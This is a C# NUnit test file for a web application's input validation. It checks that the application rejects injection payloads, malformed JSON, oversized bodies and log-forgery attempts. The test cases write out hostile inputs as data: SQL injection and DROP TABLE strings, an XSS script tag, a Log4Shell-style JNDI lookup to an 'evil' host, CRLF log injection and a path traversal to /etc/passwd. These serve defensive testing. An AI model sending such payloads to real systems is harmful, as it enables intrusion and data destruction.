using System.Net;
using System.Net.Http.Headers;
using System.Net.Http.Json;
using System.Text;
using System.Text.Json;
using NUnit.Framework;
using SafeVault.Web.Validation;

namespace SafeVault.Tests.Web;

/// <summary>
/// Input validation on the API and admin tools: malformed, oversized or unexpected input is
/// rejected at the edge, before it reaches authentication, database or logging code.
/// </summary>
[TestFixture]
public class TestApiInputValidation
{
    private const string Password = "Correct-Horse-42";
    private SafeVaultWebFactory _factory = null!;

    [OneTimeSetUp]
    public async Task OneTimeSetUp()
    {
        _factory = new SafeVaultWebFactory();
        await _factory.CreateUserAsync("alice", Password, "User");
        await _factory.CreateUserAsync("valadmin", Password, "Admin");
    }

    [OneTimeTearDown]
    public void OneTimeTearDown() => _factory.Dispose();

    private async Task<HttpResponseMessage> PostRawJsonAsync(string path, string json, string contentType = "application/json")
    {
        using var client = _factory.CreateBrowser();
        return await client.PostAsync(path, new StringContent(json, Encoding.UTF8, contentType));
    }

    private static async Task<JsonElement> ProblemAsync(HttpResponseMessage response) =>
        JsonDocument.Parse(await response.Content.ReadAsStringAsync()).RootElement;

    private async Task<string> AdminTokenAsync()
    {
        using var client = _factory.CreateBrowser();
        var response = await client.PostAsJsonAsync("/api/auth/token", new { username = "valadmin", password = Password });
        return (await ProblemAsync(response)).GetProperty("accessToken").GetString()!;
    }

    // ---------- Request bodies: declarative validation ----------

    [TestCase("""{"password":"Correct-Horse-42"}""", "Username")]
    [TestCase("""{"username":"alice"}""", "Password")]
    [TestCase("""{"username":"","password":""}""", "Username")]
    public async Task TokenRequest_WithMissingFields_Returns400ListingThem(string json, string field)
    {
        var response = await PostRawJsonAsync("/api/auth/token", json);

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.BadRequest));
        Assert.That((await ProblemAsync(response)).GetProperty("errors").TryGetProperty(field, out _), Is.True,
            $"the error names the {field} field");
    }

    [TestCase("alice' --")]                   // SQL comment injection
    [TestCase("' OR '1'='1")]                 // SQL tautology
    [TestCase("alice; DROP TABLE AspNetUsers")]
    [TestCase("<script>alert(1)</script>")]   // XSS
    [TestCase("${jndi:ldap://evil/a}")]       // Log4Shell-style lookup
    [TestCase("alice\r\nINFO: forged")]       // CRLF / log injection
    [TestCase("alice\u0000")]                 // null byte
    [TestCase("../../etc/passwd")]            // path traversal
    [TestCase("аlice")]                  // Cyrillic а: look-alike of "alice"
    public async Task TokenRequest_WithInjectionPayloadInUsername_IsRejectedBeforeAuthentication(string username)
    {
        using var client = _factory.CreateBrowser();

        var response = await client.PostAsJsonAsync("/api/auth/token", new { username, password = Password });
        string body = await response.Content.ReadAsStringAsync();

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.BadRequest));
        Assert.That(body, Does.Contain("Username may contain only letters, digits"));
        Assert.That(body, Does.Not.Contain("<script>"), "the rejected value is not echoed back");
    }

    [Test]
    public async Task TokenRequest_WithOverlongFields_IsRejected()
    {
        using var client = _factory.CreateBrowser();

        var longUser = await client.PostAsJsonAsync("/api/auth/token", new { username = new string('a', 101), password = Password });
        var longPassword = await client.PostAsJsonAsync("/api/auth/token", new { username = "alice", password = new string('p', 129) });

        Assert.That(longUser.StatusCode, Is.EqualTo(HttpStatusCode.BadRequest));
        Assert.That(longPassword.StatusCode, Is.EqualTo(HttpStatusCode.BadRequest));
    }

    [Test]
    public async Task TokenRequest_PasswordMayContainAnyCharacters()
    {
        // Passwords are only ever hashed, so quotes and symbols are fine. Rejecting them would weaken passphrases.
        const string password = "it's a \"quoted\" <pass> phrase; -- ok";
        await _factory.CreateUserAsync("quotey", password, "User");
        using var client = _factory.CreateBrowser();

        var response = await client.PostAsJsonAsync("/api/auth/token", new { username = "quotey", password });

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.OK));
    }

    // ---------- Request bodies: strict JSON shape ----------

    [Test]
    public async Task UnknownJsonProperty_IsRejected_NotSilentlyIgnored()
    {
        var response = await PostRawJsonAsync("/api/auth/token",
            """{"username":"alice","password":"Correct-Horse-42","role":"Admin"}""");

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.BadRequest));
    }

    [Test]
    public async Task DuplicateJsonProperty_IsRejected()
    {
        // A proxy that reads the first "username" and an app that reads the last could disagree.
        var response = await PostRawJsonAsync("/api/auth/token",
            """{"username":"alice","username":"valadmin","password":"Correct-Horse-42"}""");

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.BadRequest));
    }

    [TestCase("""{"username":"alice","password":""")]   // truncated
    [TestCase("""["alice","Correct-Horse-42"]""")]       // wrong shape
    [TestCase("""{"username":123,"password":true}""")]   // wrong types
    [TestCase("not json at all")]
    public async Task MalformedJson_IsRejected(string json)
    {
        var response = await PostRawJsonAsync("/api/auth/token", json);

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.BadRequest));
    }

    [Test]
    public async Task NonJsonContentType_IsRejected()
    {
        var response = await PostRawJsonAsync("/api/auth/token", "username=alice&password=Correct-Horse-42",
            "application/x-www-form-urlencoded");

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.UnsupportedMediaType));
    }

    [Test]
    public async Task WrongHttpMethod_IsRejected_NotALoginRedirect()
    {
        using var client = _factory.CreateBrowser();

        var response = await client.GetAsync("/api/auth/token"); // POST-only endpoint

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.NotFound).Or.EqualTo(HttpStatusCode.MethodNotAllowed));
        Assert.That(response.Headers.Location, Is.Null);
    }

    [Test]
    public async Task UnknownApiPath_Returns404_NotALoginRedirect()
    {
        using var client = _factory.CreateBrowser();

        var response = await client.GetAsync("/api/does-not-exist");

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.NotFound));
        Assert.That(response.Headers.Location, Is.Null);
    }

    [Test]
    public async Task OversizedBody_IsRejectedBeforeParsing()
    {
        string padding = new('x', 20_000);
        var response = await PostRawJsonAsync("/api/auth/token",
            $$"""{"username":"alice","password":"Correct-Horse-42","pad":"{{padding}}"}""");

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.RequestEntityTooLarge));
    }

    // ---------- Route values ----------

    [TestCase("/api/users/not-a-guid")]
    [TestCase("/api/users/1%27%20OR%20%271%27%3D%271")]          // ' OR '1'='1
    [TestCase("/api/users/..%2F..%2Fadmin")]
    [TestCase("/api/admin/users/abc/roles/User")]
    [TestCase("/api/admin/users/1%3B%20DROP%20TABLE/roles/User")] // 1; DROP TABLE
    public async Task MalformedIdInRoute_DoesNotMatchAnyEndpoint(string path)
    {
        using var client = _factory.CreateBrowser();
        var request = new HttpRequestMessage(path.Contains("/roles/") ? HttpMethod.Post : HttpMethod.Get, path);
        request.Headers.Authorization = new AuthenticationHeaderValue("Bearer", await AdminTokenAsync());

        var response = await client.SendAsync(request);

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.NotFound), "rejected at routing, before any handler or query");
    }

    [Test]
    public async Task UnknownRoleInRoute_IsRejected()
    {
        var alice = await _factory.FindUserAsync("alice");
        using var client = _factory.CreateBrowser();
        var request = new HttpRequestMessage(HttpMethod.Post, $"/api/admin/users/{alice!.Id}/roles/Admin'--");
        request.Headers.Authorization = new AuthenticationHeaderValue("Bearer", await AdminTokenAsync());

        var response = await client.SendAsync(request);

        Assert.That(response.StatusCode, Is.EqualTo(HttpStatusCode.BadRequest));
        Assert.That(await _factory.GetRolesAsync("alice"), Is.EqualTo(new[] { "User" }));
    }

    // ---------- Admin dashboard form fields ----------

    [TestCase("not-a-guid", "Guest")]
    [TestCase("' OR 1=1 --", "Guest")]
    [TestCase("{valid}", "Admin'; --")]
    [TestCase("{valid}", "")]
    public async Task AdminDashboard_RejectsTamperedFormFields(string userId, string role)
    {
        var alice = await _factory.FindUserAsync("alice");
        using var admin = _factory.CreateBrowser();
        await SafeVaultWebFactory.LoginAsync(admin, "valadmin", Password);

        await SafeVaultWebFactory.PostFormAsync(admin, "/Admin?handler=Assign",
            new Dictionary<string, string> { ["userId"] = userId.Replace("{valid}", alice!.Id), ["role"] = role },
            tokenFrom: "/Admin");

        Assert.That(await admin.GetStringAsync("/Admin"), Does.Contain("Invalid request."));
        Assert.That(await _factory.GetRolesAsync("alice"), Is.EqualTo(new[] { "User" }));
    }

    // ---------- Logs ----------

    [Test]
    public async Task RequestPathWithLineBreaks_CannotForgeLogEntries()
    {
        using var http = _factory.CreateBrowser(baseAddress: "http://localhost"); // triggers the HTTPS-rejection log

        await http.GetAsync("/api/x%0D%0AWarning:%20User%20admin%20authenticated");

        var entry = _factory.Logs.Single(l => l.Contains("Rejected plain-HTTP API request"));
        Assert.That(entry, Does.Not.Contain("\r").And.Not.Contain("\n"), "the request can't start a new log line");
    }

    [TestCase("normal/path", "normal/path")]
    [TestCase("a\r\nb", "a??b")]
    [TestCase("tab\there", "tab?here")]
    [TestCase("esc\u001b[31mred", "esc?[31mred")] // terminal colour-code injection
    [TestCase(null, "")]
    public void LogSanitizer_NeutralisesControlCharacters(string? input, string expected)
    {
        Assert.That(LogSanitizer.Clean(input), Is.EqualTo(expected));
    }

    [Test]
    public void LogSanitizer_TruncatesHugeValues()
    {
        Assert.That(LogSanitizer.Clean(new string('a', 10_000)), Has.Length.EqualTo(201));
    }
}
